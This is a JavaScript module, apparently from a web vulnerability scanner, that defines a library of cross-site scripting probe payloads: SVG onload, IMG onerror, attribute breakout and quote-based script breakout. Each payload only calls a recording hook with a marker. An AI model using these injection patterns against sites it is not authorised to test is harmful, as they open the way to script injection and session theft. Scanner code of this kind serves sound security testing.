function makeMarkerPayload(payloadId, marker, body) {
  return {
    id: payloadId,
    marker,
    payload: body,
  };
}

export const PAYLOAD_LIBRARY = [
  {
    id: "svg-onload",
    label: "SVG onload",
    contexts: ["html", "dom"],
    build(marker) {
      return makeMarkerPayload(
        this.id,
        marker,
        `<svg onload="window.__strixRecordXss && window.__strixRecordXss({marker:'${marker}',payloadId:'${this.id}',vector:'svg-onload',origin:location.href})"></svg>`,
      );
    },
  },
  {
    id: "img-onerror",
    label: "IMG onerror",
    contexts: ["html", "dom"],
    build(marker) {
      return makeMarkerPayload(
        this.id,
        marker,
        `<img src=x onerror="window.__strixRecordXss && window.__strixRecordXss({marker:'${marker}',payloadId:'${this.id}',vector:'img-onerror',origin:location.href})">`,
      );
    },
  },
  {
    id: "attr-autofocus",
    label: "Attribute breakout",
    contexts: ["attribute"],
    build(marker) {
      return makeMarkerPayload(
        this.id,
        marker,
        `" autofocus onfocus="window.__strixRecordXss && window.__strixRecordXss({marker:'${marker}',payloadId:'${this.id}',vector:'attr-autofocus',origin:location.href})" x="`,
      );
    },
  },
  {
    id: "script-breakout-single",
    label: "Single quote JS breakout",
    contexts: ["javascript"],
    build(marker) {
      return makeMarkerPayload(
        this.id,
        marker,
        `';window.__strixRecordXss&&window.__strixRecordXss({marker:'${marker}',payloadId:'${this.id}',vector:'script-breakout-single',origin:location.href});//'`,
      );
    },
  },
  {
    id: "script-breakout-double",
    label: "Double quote JS breakout",
    contexts: ["javascript"],
    build(marker) {
      return makeMarkerPayload(
        this.id,
        marker,
        `";window.__strixRecordXss&&window.__strixRecordXss({marker:'${marker}',payloadId:'${this.id}',vector:'script-breakout-double',origin:location.href});//`,
      );
    },
  },
];

export function getPayloadDefinitionsByIds(payloadIds) {
  const wanted = new Set(payloadIds);
  return PAYLOAD_LIBRARY.filter((item) => wanted.has(item.id));
}

export function defaultPayloadIds(maxPayloads = 4) {
  return PAYLOAD_LIBRARY.slice(0, maxPayloads).map((item) => item.id);
}
